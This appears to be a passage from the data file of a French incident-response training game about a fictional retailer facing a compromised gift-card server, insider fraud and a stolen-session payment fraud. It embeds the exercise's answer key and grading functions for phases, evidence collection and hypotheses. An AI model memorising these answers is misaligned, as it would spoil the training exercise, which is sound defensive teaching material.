  rep: ['Reporting', 'Informer', 'Qui doit le savoir, et par qui ?', 'Les bonnes personnes prévenues, avec des faits datés.', 'Attendre de tout comprendre avant de parler.'],
  rec: ['Recovery', 'Rétablir', 'Quand peut-on rouvrir ?', 'Un service rendu, essayé avec le métier, surveillé.', 'Rouvrir sur la machine compromise.'],
  rem: ['Remediation', 'Corriger la cause', 'Pourquoi cela a-t-il été possible ?', 'La cause retirée partout où elle existe.', 'Bloquer une adresse et appeler cela une correction.'],
  les: ['Lessons learned', 'Tirer les leçons', 'Que changeons-nous pour la prochaine fois ?', 'Des actions avec un nom, une date et une vérification.', 'Chercher un coupable au lieu d\'une condition.'],
};
X.PHO = keys(X.PH);
X.LOG1 = {
  l1: ['09:12', 'Sonia appelle : la page des cartes cadeaux met quarante secondes à répondre.'], l2: ['09:20', 'Hugo regarde srv-carte01 : processeur à 100 % depuis 2 h 10 du matin.'], l3: ['09:24', 'Priorité 2. Quentin prend le dossier, Léa note.'],
  l4: ['09:41', 'Dix clients à la fois sur la page. La boutique respire.'], l5: ['10:05', 'Karim appelle Sonia et Claire : service ralenti, prochain point à 11 h.'], l6: ['10:28', 'Dans top, Quentin voit un programme inconnu, cadosync. Noté, laissé de côté.'],
  l7: ['10:30', 'Redémarrage de srv-carte01, sans copie. Processeur à 4 %.'], l8: ['10:50', 'Limite retirée. Vente d\'essai réussie avec Sonia.'], l9: ['11:15', 'Ticket fermé. Cause : charge élevée.'], l10: ['11:20', 'Retour d\'expérience : sans objet, le service est revenu.'],
};
X.VERD = { ok: 'Conduite', part: 'Incomplète', no: 'Absente' };
X.PH1 = { det: ['part', ['l6']], res: ['ok', ['l3']], mit: ['part', ['l7']], rep: ['part', ['l5', 'l6']], rec: ['ok', ['l8']], rem: ['no', ['l9']], les: ['no', ['l10']] };
X.phOk = (L, p) => { const z = L.w.ph[p] || {}, t = X.PH1[p]; return z.v === t[0] && t[1].includes(z.l); };

// suites à donner : un budget en demi-journées, une faille par action
X.RX = {
  1: { cap: 3, gaps: { det: 'Un élément étrange est resté sans suite', mit: 'Un redémarrage a effacé les traces', rep: 'La sécurité n\'a pas été prévenue', rem: 'La cause n\'a pas été cherchée', les: 'Personne n\'a relu l\'incident' },
    acts: { a5: ['Doubler la puissance de srv-carte01', 1.5, ''], a2: ['Écrire dans la fiche : copier avant de redémarrer', 0.5, 'mit'], a8: ['Poser une alerte à 90 % sur le processeur', 0.5, ''], a1: ['Chercher l\'origine de cadosync, sur une copie du serveur', 1, 'rem'], a7: ['Former la boutique à signaler un incident', 1.5, ''], a4: ['Relire l\'incident vendredi, avec Quentin et Sonia', 0.5, 'les'], a6: ['Exiger l\'accord de Karim avant tout redémarrage', 0.5, ''], a9: ['Donner un nom et une date à chaque élément inexpliqué', 0.5, 'det'], a3: ['Appeler Marion dès qu\'un programme inconnu est vu', 0.5, 'rep'] } },
  8: { cap: 2.5, gaps: { pay: 'Un RIB a changé sans que personne rappelle', ses: 'Une session volée a servi quatre jours', reg: 'Une règle de boîte cachait les réponses', who: 'Le numéro du service rappel était introuvable' },
    who: { claire: 'Claire Dubois', quentin: 'Quentin Lemaire', sofiane: 'Sofiane Benali', lea: 'Léa Martin' },
    acts: { b5: ['Changer tous les mots de passe d\'Aurora', 1.5, ''], b2: ['Refuser une session venue d\'un appareil non géré', 1, 'ses', 'quentin'], b6: ['Rappeler la charte informatique à Thomas', 0.5, ''], b1: ['Rappeler le fournisseur au numéro du contrat', 0.5, 'pay', 'claire'], b8: ['Lancer une campagne de faux hameçonnage', 1, ''], b4: ['Garder ce numéro hors ligne, et l\'essayer deux fois par an', 0.5, 'who', 'lea'], b3: ['Alerter sur toute règle qui cache des messages', 0.5, 'reg', 'sofiane'], b7: ['Demander deux signatures à partir de 10 000 euros', 0.5, ''] } },
};
X.rxCost = L => keys(L.w.rx).reduce((s, k) => s + X.RX[L.n].acts[k][1], 0);
X.rxMiss = L => { const R = X.RX[L.n], got = keys(L.w.rx).filter(k => { const a = R.acts[k], z = L.w.rx[k]; return a[2] && z.g === a[2] && (!R.who || z.w === a[3]); }).map(k => R.acts[k][2]); return keys(R.gaps).filter(g => !got.includes(g)); };
X.rxOk = L => X.rxCost(L) <= X.RX[L.n].cap && !X.rxMiss(L).length;
X.RXNO = {
  det: 'Le 24 mai, un autre détail étrange apparaît. Il est noté, puis oublié.', mit: 'Le 24 mai, quelqu\'un redémarre le serveur. Les traces partent avec la mémoire.', rep: 'Le 24 mai, Marion apprend l\'affaire par la boutique, à midi.', rem: 'Le 24 mai, cadosync tourne encore. Il n\'était jamais parti.', les: 'Le 24 mai, chacun refait les mêmes gestes : personne n\'a relu les premiers.',
  pay: 'En septembre, un autre fournisseur « change de banque ». Le virement part.', ses: 'En septembre, une session volée le lundi sert encore le jeudi.', reg: 'En septembre, une règle range les alertes de la banque dans un dossier que personne n\'ouvre.', who: 'En septembre, on cherche le numéro du service rappel pendant vingt minutes.',
};

// ===================================================================== 4. un temps court, des traces qui disparaissent
/* src : { nom, détail, durée par méthode, m: { méthode: [libellé, durée, bonne ?, ce qui se passe] }, dl: limite (minutes), late: ce qui se passe si l'on arrive trop tard }
   must : ce qu'il faut recueillir ; skip : ce que l'on peut laisser, avec les phrases qui le justifient */
X.PLAN = {
  3: { t0: 840, t1: 900, verb: 'Recueillir', must: ['tel', 'cam', 'ent', 'mel', 'cad'], skip: { wif: ['w1'], por: ['p1'], per: ['r1'], log: ['g1'] },
    src: {
      por: ['Portable de Séverin', 'Éteint, disque chiffré', { img: ['Copier le disque maintenant', 45, 1, 'La copie est bonne. Elle a pris quarante-cinq minutes.'], ouv: ['L\'allumer et regarder', 10, 0, 'Windows écrit des centaines de fichiers en démarrant. Le disque n\'est plus celui d\'hier.'] }, 9999, ''],
      wif: ['Table du contrôleur Wi-Fi', 'Qui était connecté, et où', { exp: ['Exporter la table', 10, 1, 'La table est exportée. srv-log01 contenait la même.'], pho: ['Photographier l\'écran', 5, 0, 'Trois lignes sur quarante sont lisibles.'] }, 870, 'Le contrôleur a redémarré à 14 h 30 : la table est vide.'],
      cam: ['Caméra de la caisse', 'Samedi 22 mai, 14 h 40', { exp: ['Exporter la séquence d\'origine', 15, 1, 'Séquence d\'origine, avec son lecteur et son empreinte.'], fil: ['Filmer l\'écran avec un téléphone', 5, 0, 'Une vidéo de vidéo : ni date fiable, ni format d\'origine.'] }, 880, 'À 14 h 40, l\'enregistreur a recouvert la scène de samedi.'],
      per: ['Téléphone personnel de Séverin', 'Posé sur son bureau', { cop: ['Le copier avec les autres', 10, 0, 'Personne n\'avait ce droit. L\'avocate demande que tout soit rendu.'], sai: ['Le mettre sous scellé', 5, 0, 'Aurora a gardé un objet qui ne lui appartient pas.'] }, 9999, ''],
      tel: ['Téléphone de service de Séverin', 'Allumé, déverrouillé', { avi: ['Mode avion, batterie externe, puis extraction', 10, 1, 'Il reste ouvert et coupé du réseau. L\'extraction aboutit.'], off: ['L\'éteindre, puis le mettre sous scellé', 5, 0, 'Au redémarrage, il demande un code que personne n\'a.'], sac: ['Le glisser tel quel dans un sachet', 5, 0, 'Dans un sachet ordinaire, il reste connecté. L\'effacement est passé.'] }, 860, 'À 14 h 20, l\'effacement à distance est arrivé avant toi.'],
      log: ['Journaux de srv-log01', 'Copie centrale des journaux', { exp: ['Extraire la période', 20, 1, 'La période est extraite.'], cap: ['Capturer l\'écran de recherche', 5, 0, 'Une image ne se vérifie pas, et ne se filtre pas.'] }, 9999, ''],
      cad: ['Portail de support Cadoline', 'Chez l\'éditeur, hors d\'Aurora', { dem: ['Demander par écrit la conservation et l\'export', 10, 1, 'Cadoline confirme : la période est gelée, l\'export suivra.'], mdp: ['Entrer avec le compte de Séverin', 5, 0, 'Une connexion de plus à son nom, faite par toi.'] }, 900, 'Cette nuit, les lignes les plus anciennes disparaissent chez l\'éditeur.'],
      mel: ['Messagerie de Séverin', 'Boîte professionnelle', { gel: ['Suspendre l\'effacement de cette boîte', 5, 1, 'Rien ne s\'efface plus. La lecture attendra l\'avis de l\'avocate.'], exp: ['Exporter toute la boîte', 40, 1, 'Tout est exporté, courriers privés compris.'], lir: ['L\'ouvrir et lire les messages récents', 10, 0, 'Des messages non lus passent à « lu ». Personne n\'avait autorisé la lecture.'] }, 900, 'La purge de la nuit emporte un jour de messages.'],
      ent: ['Connexions Microsoft Entra', 'Compte de Séverin, 25 avril', { exp: ['Exporter le journal complet, en JSON', 15, 1, 'La connexion du 25 avril y est, avec sa session et son adresse.'], cap: ['Faire une capture d\'écran', 5, 0, 'La capture montre dix lignes, sans identifiant de session.'], ret: ['Allonger la durée de conservation', 5, 0, 'Le réglage vaut pour la suite. Le 25 avril disparaît quand même.'] }, 900, 'Dans la nuit, le 25 avril sort du journal.'],
    } },
  8: { t0: 920, t1: 960, verb: 'Faire', must: ['ban', 'ses', 'pag', 'pai', 'nor'], skip: { tho: ['x1'], per: ['x2'], jou: ['x3'] },
    src: {
      tho: ['Interroger Thomas', 'Il est au siège', { ent: ['Le recevoir seul, sans attendre', 20, 0, 'L\'entretien n\'a ni témoin ni cadre. L\'avocate l\'écarte.'], ecr: ['Lui demander un récit par messagerie', 5, 0, 'Sa boîte est lue par quelqu\'un d\'autre. Le récit aussi.'] }, 9999, ''],
      ses: ['Compte de Thomas', 'Une session ouverte ailleurs', { rev: ['Couper ses sessions et bloquer l\'accès, garder la boîte', 10, 1, 'La session volée ne répond plus. La boîte est intacte.'], mdp: ['Changer son mot de passe', 5, 0, 'La session déjà ouverte continue de lire la boîte.'], sup: ['Supprimer le compte', 5, 0, 'La règle, les messages et leurs dates partent avec lui.'] }, 945, 'À 15 h 45, le visiteur a relevé la boîte et lu vos échanges.'],
      jou: ['Journaux Entra et proxy', 'Du 16 au 21 juin', { exp: ['Les exporter', 10, 1, 'Un second export, identique au premier.'], cap: ['Les capturer', 5, 0, 'Des images, sans les champs utiles.'] }, 9999, ''],
      pag: ['La fausse page', 'connexion-securisee.example', { iso: ['La capturer depuis un poste isolé, heure et empreinte notées', 10, 1, 'Page, certificat et adresse sont gardés.'], mar: ['L\'ouvrir depuis ton poste', 5, 0, 'Le fraudeur voit passer une adresse d\'Aurora.'], abu: ['Demander son retrait tout de suite', 5, 0, 'Elle disparaît avant d\'avoir été gardée.'] }, 955, 'À 15 h 55, l\'hébergeur a retiré la page.'],
      per: ['Le téléphone perdu', 'Géolocalisation', { geo: ['Le localiser', 20, 0, 'Aucune réponse : il est éteint depuis vendredi.'], eff: ['L\'effacer à distance', 5, 0, 'L\'ordre attend. Il détruira une pièce le jour où l\'appareil se rallumera.'] }, 9999, ''],
      ban: ['Le virement de 48 200 euros', 'Parti à 14 h 10', { tel: ['Appeler la banque, au numéro du contrat, avec Claire', 10, 1, 'Le service rappel a bloqué 48 200 euros chez la banque du destinataire.'], for: ['Remplir le formulaire en ligne', 5, 0, 'Réponse sous un jour ouvré.'], rep: ['Appeler le numéro écrit dans le courriel', 5, 0, 'La personne au bout du fil est très aimable. C\'est le fraudeur.'] }, 930, 'Le service rappel a fermé à 15 h 30.'],
      nor: ['Nora, la DPO', 'La boîte contient des contrats et des adresses', { tel: ['L\'appeler, avec ce qu\'on sait et ce qu\'on ignore', 5, 1, 'Nora ouvre son évaluation avant de partir.'], mel: ['Lui écrire sur la messagerie', 5, 0, 'Elle le lira demain, et le visiteur peut-être avant.'] }, 960, 'Nora est dans le train jusqu\'à demain.'],
      pai: ['Les autres paiements', 'Une série part à 16 h', { sus: ['Suspendre la série avec Maud', 5, 1, 'Deux autres RIB avaient changé ce mois-ci.'], ver: ['Relire chaque facture à l\'écran', 25, 0, 'Une facture sur trois est relue quand la série part.'] }, 960, 'À 16 h, la série est partie.'],
    } },
};
X.BENCH = { t0: 540, src: { con: ['Connexions ouvertes', 1, 548], pro: ['Programmes en cours', 1, 562], mem: ['Mémoire vive', 10, 562], tmp: ['Dossier temporaire en mémoire', 2, 566], jou: ['Journaux de la machine', 5, 600], dis: ['Disque entier', 60, 9999], cen: ['Journaux centralisés', 5, 9999] } };
X.play = (P, q) => { let t = P.t0; return q.map(([s, m]) => { const z = P.src[s], M = z[2][m], b = t; t += M[1]; const late = t > z[3]; return { s, m, b, e: t, ok: !late && !!M[2] && t <= P.t1, late, over: t > P.t1, w: late ? z[4] : t > P.t1 ? 'La fenêtre est fermée avant la fin.' : M[3] }; }); };
X.bench = q => { let t = X.BENCH.t0; return q.map(s => { const z = X.BENCH.src[s], b = t; t += z[1]; return { s, b, e: t, ok: t <= z[2] }; }); };
X.planOk = (L, s) => { const r = X.play(X.PLAN[L.n], L.w.q).find(z => z.s === s); return !!r && r.ok; };
X.skipOk = (L, s) => !L.w.q.some(z => z[0] === s) && X.PLAN[L.n].skip[s].includes(L.w.sk[s]);
X.planDur = L => L.w.q.reduce((t, [s, m]) => t + X.PLAN[L.n].src[s][2][m][1], 0);

// ===================================================================== 5. qui parle à qui
X.TRG = { sou: ['Au premier signal', 540], dec: ['Quand l\'incident est déclaré', 560], per: ['Quand des données personnelles sont peut-être touchées', 585], sal: ['Quand un salarié est visé', 610], abr: ['Quand les preuves sont à l\'abri', 690], dir: ['Quand la direction l\'a décidé', 960] };
X.SPK = { karim: 'Karim, DSI', marion: 'Marion, RSSI', gerard: 'Gérard, président', amandine: 'Amandine, DRH', nora: 'Nora, DPO', sonia: 'Sonia, boutique' };
X.CAN = { tel: 'Appel direct', dos: 'Dossier de crise, accès limité', rdv: 'En face, porte fermée', cou: 'Courrier recommandé', pla: 'Plainte signée', mes: 'Messagerie habituelle' };
// public : [nom, moments, voix, canaux, phrases, trop tôt, trop tard, mauvaise voix, mauvais canal]
X.PUB = {
  dir: ['Gérard, la direction', ['dec'], ['karim'], ['tel', 'rdv'], ['e1'], 'Gérard est réveillé pour une page lente. La fois suivante, il ne répond pas.', 'Gérard apprend l\'affaire par la presse locale. Il annule sa réunion pour la comprendre.', 'Gérard reçoit deux versions, et demande laquelle est la bonne.', 'Le message attend dans une file de deux cents autres.'],
  dpo: ['Nora, la DPO', ['per'], ['marion'], ['dos'], ['e2'], 'Nora ouvre un dossier de violation pour un incident sans aucune donnée.', 'Nora apprend tard ce qu\'Aurora savait déjà. Son évaluation commence avec des heures de retard.', 'Nora reçoit un résumé sans pièce. Elle rappelle Marion pour tout reprendre.', 'Nora n\'a pas les pièces, ou les reçoit là où d\'autres les lisent.'],
  rhu: ['Amandine, les ressources humaines', ['sal'], ['marion'], ['tel', 'rdv'], ['e3'], 'Le nom d\'un salarié circule avant le moindre fait.', 'Amandine découvre l\'enquête quand le salarié lui en parle.', 'La nouvelle passe par une personne de plus que nécessaire.', 'Quatre personnes du service lisent le nom du salarié.'],
  avo: ['L\'avocate d\'Aurora', ['sal'], ['karim', 'gerard'], ['tel'], ['e4'], 'L\'avocate facture deux heures pour une page lente.', 'Un premier entretien a déjà eu lieu, sans elle. Elle demande de le refaire.', 'L\'avocate répond qu\'elle ne reçoit ses instructions que de la direction.', 'L\'avis arrive trois jours plus tard, ou se lit ailleurs que chez elle.'],
  sev: ['Séverin, le salarié visé', ['abr'], ['amandine'], ['rdv'], ['e5'], 'À 9 h 40, Séverin est prévenu. À 10 h, son téléphone de service est vide. Personne ne saura jamais pourquoi.', 'Séverin apprend par un collègue qu\'on l\'accuse depuis deux jours.', 'Séverin est interrogé par quelqu\'un qui n\'a pas à le faire. L\'entretien est contesté.', 'Séverin reçoit une accusation par écrit, sans pouvoir répondre.'],
  edi: ['Cadoline, l\'éditeur', ['abr'], ['karim'], ['cou'], ['e6'], 'Cadoline, prévenue, change toutes ses clés. L\'accès suspect disparaît avant d\'avoir été compris.', 'Cadoline répond que le délai du contrat est dépassé.', 'Cadoline demande qui a le pouvoir d\'engager Aurora.', 'Le contrat ne reconnaît pas cette forme : le délai n\'a pas commencé.'],
  pol: ['La police', ['dir'], ['gerard'], ['pla'], ['e7'], 'Une plainte part sur un soupçon. Elle vise un salarié innocent.', '', 'La plainte n\'est pas signée par une personne qui peut engager Aurora.', 'Un appel n\'ouvre pas de dossier. Il faudra revenir.'],
};
X.PUBO = keys(X.PUB);
X.pubBad = (L, k) => { // conséquences d'une règle, dans l'ordre : moment, voix, canal
  const P = X.PUB[k], r = L.w.pub[k] || {}, o = []; if (!P[1].includes(r.t)) o.push(X.TRG[r.t] && X.TRG[r.t][1] < X.TRG[P[1][0]][1] ? P[5] : P[6]); if (!P[2].includes(r.w)) o.push(P[7]); if (!P[3].includes(r.c)) o.push(P[8]); return o.filter(Boolean);
};
X.pubOk = (L, k) => !X.pubBad(L, k).length;

// ===================================================================== 6. hypothèses et mains de l'enquête
X.HY = { h1: 'Thomas a écrit lui-même', h2: 'Quelqu\'un a trouvé son téléphone', h3: 'Une fausse page a volé sa session' };
X.HP = {
  p1: ['Proxy', 'Le 17 juin à 9 h 51, Thomas envoie le formulaire d\'une page qui imite celle d\'Aurora.', []], p2: ['Téléphone', 'Il s\'éteint le vendredi 18 juin à 21 h 40, et ne se rallume pas.', ['h2']], p3: ['Connexions', 'La session 9c51f0 s\'ouvre le jeudi 17 juin à 9 h 52. Ce jour-là, Thomas a encore son téléphone.', ['h2']],
  p4: ['Témoignage de Loïc', 'Lundi, de 7 h 50 à 8 h 40, Thomas marche avec moi au stade, sans ordinateur ni téléphone.', ['h1']], p5: ['Formation', 'En mars, Thomas a reconnu le faux courriel de l\'exercice.', []],
};
X.HS = { s1: 'La session de Thomas est certainement volée : l\'adresse étrangère suffit à le prouver.', s2: 'Thomas est mis hors de cause, et l\'auteur se trouve à l\'étranger.', s3: 'Une session volée explique toutes les pièces. L\'auteur reste inconnu.', s4: 'Thomas a laissé voler sa session : il répond de la perte.' };
X.hyOk = L => keys(X.HP).every(p => keys(X.HY).every(h => ((L.w.hy[p] || {})[h] === '-') === X.HP[p][2].includes(h) && !!(L.w.hy[p] || {})[h])) && L.w.hc === 'h3' && L.w.hs === 's3';
X.TY = { adm: ['Administrative', 'interne'], cri: ['Criminal', 'pénale'], civ: ['Civil', 'civile'], reg: ['Regulatory', 'réglementaire'], ind: ['Industry standards', 'd\'une norme'] };
X.LD = { marion: 'Marion, RSSI', maud: 'Maud, comptable', police: 'La capitaine Rouvier', avocate: 'L\'avocate d\'Aurora', nora: 'Nora, DPO' };
X.GS = { g4: 'Promettre un paiement au fournisseur', g1: 'Interroger Thomas sans attendre', g5: 'Transmettre toute la boîte, sans tri', g2: 'Remettre la boîte de Thomas à neuf', g3: 'Répondre au fraudeur pour le retenir' };
X.MO = {
  m1: ['Lundi 21 juin, 15 h 10', 'Maud a payé sans rappeler le fournisseur, alors que la règle interne le demande.', 'adm', 'marion', ['g1'], 'Un entretien sans cadre fragilise tout ce qui suivra.'], m2: ['Mardi 22 juin, 11 h', 'Gérard a signé la plainte. La capitaine Rouvier ouvre son dossier.', 'cri', 'police', ['g2', 'g3'], 'L\'enquêtrice a demandé deux choses : ne rien changer, ne rien répondre.'],
  m3: ['Jeudi 24 juin, 9 h', 'Textiles Morvan réclame ses 48 200 euros, par la voix de son conseil.', 'civ', 'avocate', ['g4'], 'Une promesse écrite devient une dette reconnue.'], m4: ['Vendredi 25 juin, 14 h', 'La CNIL demande quelles données contenait la boîte, et ce qu\'Aurora en a déduit.', 'reg', 'nora', ['g5'], 'On répond à la question posée, avec les pièces utiles. Le reste contient la vie d\'autres personnes.'],
};
X.moOk = (L, k) => { const z = L.w.mo[k] || {}, m = X.MO[k]; return z.t === m[2] && z.w === m[3] && m[4].includes(z.g); };

// ===================================================================== 7. bancs d'exercice
X.FIL = { reg: ['Chaque remise est écrite, avec l\'heure et les deux noms', 'Qui avait la pièce entre mercredi et jeudi ?'], emp: ['L\'empreinte est calculée à la collecte, puis relue', 'Comment savez-vous que le fichier n\'a pas changé ?'], cof: ['L\'original dort dans un coffre à accès compté', 'Combien de personnes pouvaient y toucher ?'], cop: ['L\'analyse se fait sur une copie', 'Votre outil n\'a-t-il pas modifié ce qu\'il lisait ?'] };
X.REC = { per: ['Elle aide à répondre à la question', 'Relevant', 'Vraie, mais sans rapport : elle encombre le dossier.'], dro: ['Aurora avait le droit de la recueillir', 'Legally obtained', 'Elle peut être écartée, et sa collecte reprochée à Aurora.'], int: ['On peut montrer qu\'elle n\'a pas changé', 'Reliable', 'Exacte peut-être, mais rien ne permet de le vérifier.'], ori: ['On sait dire ce que c\'est et d\'où elle vient', 'Authentic', 'Une page sans origine : n\'importe qui a pu l\'écrire.'] };
X.utc = c => { let t = c.h * 60 + c.m - c.z * 60 - c.s, j = 0; while (t < 0) { t += 1440; j--; } while (t >= 1440) { t -= 1440; j++; } return { t, j }; };
X.ART = {
  mem: ['Mémoire vive', 'Ordinateur', 'Jusqu\'à l\'arrêt', 'Programmes, connexions, clés en clair, commandes tapées.', 'L\'outil qui la copie en modifie un peu. On le note.'], con: ['Connexions et sessions ouvertes', 'Ordinateur', 'Quelques secondes à quelques heures', 'Avec qui la machine parle, et quel programme parle.', 'Une connexion fermée ne laisse presque rien.'],
  dis: ['Disque', 'Ordinateur', 'Des années, sauf effacement', 'Fichiers, dates, journaux, restes de fichiers effacés.', 'Un SSD peut effacer pour de bon les blocs libérés, sans qu\'on le lui demande.'], jou: ['Journaux de la machine', 'Ordinateur', 'Jusqu\'à leur rotation', 'Connexions, commandes, démarrages.', 'L\'administrateur de la machine peut les modifier.'],
  met: ['Métadonnées d\'un document', 'Données', 'Autant que le fichier', 'Auteur, dates, appareil, parfois un lieu.', 'Elles se modifient. Elles orientent, elles ne concluent pas seules.'], bas: ['Base de données', 'Données', 'Selon la purge', 'Qui a créé ou changé une ligne, si l\'audit est actif.', 'Sans audit, on voit le résultat, pas l\'auteur.'],
  cap: ['Capture de trames', 'Réseau', 'Seulement si on capturait', 'Le contenu exact d\'un échange non chiffré, les volumes, les noms demandés.', 'Elle ne remonte pas dans le passé.'], flu: ['Flux, pare-feu, proxy, DNS', 'Réseau', 'Selon la rétention, un an chez Aurora', 'Qui a parlé à qui, quand, combien.', 'Le contenu n\'y est pas. L\'adresse désigne une machine, pas une personne.'], dhc: ['Baux DHCP et associations Wi-Fi', 'Réseau', 'Quelques heures à quelques jours', 'Quelle machine portait cette adresse à cette heure.', 'Sans eux, une adresse interne ne désigne plus rien.'],
  tel: ['Téléphone', 'Mobile', 'Tant qu\'il reste allumé et isolé', 'Messages, appels, photos, positions, notifications.', 'Éteint, il demande un code. Connecté, il peut être effacé à distance.'], sim: ['Carte SIM et opérateur', 'Mobile', 'Selon la loi et l\'opérateur', 'Numéro, abonné, relais utilisés.', 'L\'opérateur répond à la justice, pas à l\'employeur.'], sau: ['Sauvegarde du téléphone', 'Mobile', 'Autant que l\'ordinateur ou le cloud qui la garde', 'Une photo du téléphone à une date.', 'Elle peut contenir la vie privée : même prudence.'],
  ide: ['Connexions du fournisseur d\'identité', 'Cloud', '30 jours avec Entra ID P1 ou P2', 'Compte, adresse, session, second facteur.', 'Allonger la durée ne fait pas revenir ce qui est parti.'], aud: ['Audit d\'une messagerie en ligne', 'Cloud', 'Selon l\'abonnement', 'Règles créées, messages envoyés, éléments ouverts.', 'Vérifie ce que ton abonnement enregistre avant d\'en avoir besoin.'], ins: ['Instantané d\'une machine virtuelle', 'Cloud', 'Tant qu\'on le garde', 'Le disque entier, sans toucher la machine.', 'Sans option mémoire, il oublie la mémoire vive.'], saa: ['Journaux d\'un éditeur en ligne', 'Cloud', 'Ce que dit le contrat', 'Ce que l\'éditeur accepte de montrer.', 'Tu ne copies pas le disque : tu demandes, par écrit, et vite.'],
};

// ===================================================================== 8. documents, opérations, états de départ
X.DAYS = { 1: '2027-05-21', 2: '2027-05-24', 3: '2027-05-25', 4: '2027-05-26', 5: '2027-05-27', 6: '2027-05-28', 7: '2027-06-08', 8: '2027-06-21' };
X.WHO = { karim: 'Karim Haddad, DSI', marion: 'Marion Chevalier, RSSI', gerard: 'Gérard Blanc, président', nora: 'Nora Belkacem, DPO', amandine: 'Amandine Brun, directrice des ressources humaines', avocate: 'L\'avocate d\'Aurora', sonia: 'Sonia Pereira, responsable de la boutique', sofiane: 'Sofiane Benali, administrateur', quentin: 'Quentin Lemaire, administrateur', lea: 'Léa Martin, centre de services', ysee: 'Ysé Santerre, experte en investigation numérique', claire: 'Claire Dubois, DAF', rouvier: 'Capitaine Nadège Rouvier, police judiciaire', maud: 'Maud Perrin, comptable' };
const pp = (...l) => l.map(t => `<p>${t}</p>`).join('');
X.DOCS = {
  // mission 1
  d1a: { n: [1], from: 'karim', t: 'L\'incident du 12 mai', b: pp('Le site des cartes cadeaux a ralenti le 12 mai. Deux heures plus tard, tout remarchait. Le ticket est fermé.', 'Sonia me dit que cela recommence, un peu, certains matins. Relis ce dossier avant que je le range.', 'Je peux te donner trois demi-journées de travail pour la suite. Pas une de plus : la fête des Mères arrive.') },
  d1b: { n: [1], from: 'marion', t: 'Ma grille de relecture', b: pp('Sept phases, sept questions. Une phase est conduite, incomplète ou absente. Donne-moi chaque fois la ligne qui le montre.') + '<dl class="cin-dd"><div><dt>Detection</dt><dd>L\'anomalie est constatée, et chaque élément étrange est suivi jusqu\'à une explication.</dd></div><div><dt>Response</dt><dd>Quelqu\'un pilote, quelqu\'un note, la priorité est dite.</dd></div><div><dt>Mitigation</dt><dd>Le dommage est contenu, sans détruire ce qui pourrait l\'expliquer.</dd></div><div><dt>Reporting</dt><dd>Tous ceux que la fiche prévoit sont prévenus. Pour un programme inconnu, la fiche me prévoit, moi.</dd></div><div><dt>Recovery</dt><dd>Le service est rendu, et le métier l\'a vérifié.</dd></div><div><dt>Remediation</dt><dd>La cause est trouvée, puis retirée.</dd></div><div><dt>Lessons learned</dt><dd>L\'équipe a relu l\'incident, et change quelque chose.</dd></div></dl>' },
  // mission 2
  d2a: { n: [2], from: 'sonia', t: 'Des cartes que personne n\'a payées', b: pp('Ce matin, j\'ai compté. Soixante et une cartes cadeaux de cent euros ont été dépensées. Aucune n\'est dans les ventes.', 'Toutes portent le nom de Séverin Pontet, qui gère les cartes. Il est en congé depuis vendredi.') },
  d2b: { n: [2], from: 'sofiane', t: 'Ce que voit la sonde', b: pp('Depuis deux semaines, srv-carte01 ouvre chaque heure une connexion vers <b>198.51.100.61</b>. Elle commence à la minute 40 et se ferme à la minute 55.', 'Le trafic s\'arrête pour de bon chaque matin vers <b>9 h 05</b>, et reprend la nuit suivante. Je pense que le programme se termine tout seul et range derrière lui.') },
  d2c: { n: [2], from: 'marion', t: 'La clé d\'outils et la clé de scellés', b: pp('Deux clés USB sont branchées sur srv-carte01.', '<code>/media/outils</code> contient nos propres programmes, en lecture seule. <code>/media/scelles</code> reçoit les pièces.', 'Quand une machine est peut-être tombée, je ne crois plus ses commandes. Compare, si tu en doutes.', 'N\'écris rien ailleurs que sur la clé de scellés. N\'arrête rien.') },
  // mission 3
  d3a: { n: [3], from: 'marion', t: 'Une heure, pas deux', b: pp('Il est 14 h. Je te laisse le bureau de Séverin et la salle technique jusqu\'à 15 h. Ensuite, réunion avec l\'avocate.', 'Personne d\'autre n\'est disponible. Ce qui peut attendre attendra. Ce qui existe deux fois aussi.'), ph: [['m1', 'Après 15 h, plus personne ne touchera à ces appareils avant demain matin.']] },
  d3b: { n: [3], from: 'quentin', t: 'État des appareils', b: pp('J\'ai fait le tour ce matin.'), ph: [['p1', 'Le portable de Séverin est éteint, chiffré, et au coffre sous scellé depuis hier soir.'], ['q1', 'Son téléphone de service est allumé et déverrouillé. Batterie : 22 %.'], ['q2', 'La gestion des appareils l\'effacera à 14 h 20 : la demande de retrait est partie ce matin.'], ['w1', 'Le contrôleur Wi-Fi recopie chaque association sur srv-log01, au fil de l\'eau.'], ['w2', 'Il redémarre à 14 h 30 pour sa mise à jour, et sa table se vide.']] },
  d3c: { n: [3], from: 'sofiane', t: 'Durées de conservation', b: pp('Ce que j\'ai vérifié, source par source.'), ph: [['g1', 'srv-log01 garde un an les journaux de sécurité.'], ['g2', 'Entra ID garde trente jours de connexions. Celle du 25 avril est la plus ancienne qui nous intéresse.'], ['g3', 'La messagerie efface chaque nuit les messages de plus de trente jours.'], ['g4', 'L\'enregistreur des caméras garde soixante-douze heures. Samedi, l\'homme de la caisse apparaît à 14 h 40.'], ['g5', 'Le portail de Cadoline montre quatorze jours. La visite du 12 mai est la première ligne de la liste.']] },
  d3d: { n: [3], from: 'avocate', t: 'Ce que vous pouvez prendre', b: pp('Avant toute collecte chez un salarié, deux règles.'), ph: [['r1', 'Le téléphone personnel appartient à Séverin : vous n\'y touchez pas.'], ['r2', 'Ses messages professionnels peuvent être conservés. Leur lecture attend mon avis.'], ['r3', 'Ne vous connectez jamais avec son compte.']] },
  // mission 4
  d4a: { n: [4], from: 'ysee', t: 'Par où commencer', b: pp('L\'image du disque de srv-carte01 est dans <code>/srv/scelles/2027-014</code>. On ne travaille jamais dessus : copie, puis vérifie la copie.', 'La partition Linux commence au secteur que donne <code>mmls</code>. Toutes mes chronologies sont en <b>UTC</b>. L\'heure de Paris a deux heures d\'avance en mai.', 'Méfie-toi des dates trop sages. Un intrus change la date de modification d\'un fichier. Il change rarement celle de l\'inode : le système l\'écrit sans lui demander.') },
  d4b: { n: [4], from: 'marion', t: 'Ce que je veux dans la chronologie', b: pp('Quatre faits, dans <code>/srv/travail/chronologie.csv</code>, une ligne chacun : <code>utc;inode;fait</code>.', '<b>La porte</b> : la clé ajoutée. <b>La cachette</b> : l\'outil remplacé pour cacher le programme. <b>Le retour</b> : ce qui relance le programme chaque nuit. <b>Le compte emprunté</b> : le jeton de Séverin, lu.', 'Écris l\'heure sous la forme <code>2027-05-11T23:52:10Z</code>. Une heure fausse ferait tomber les trois autres.') },
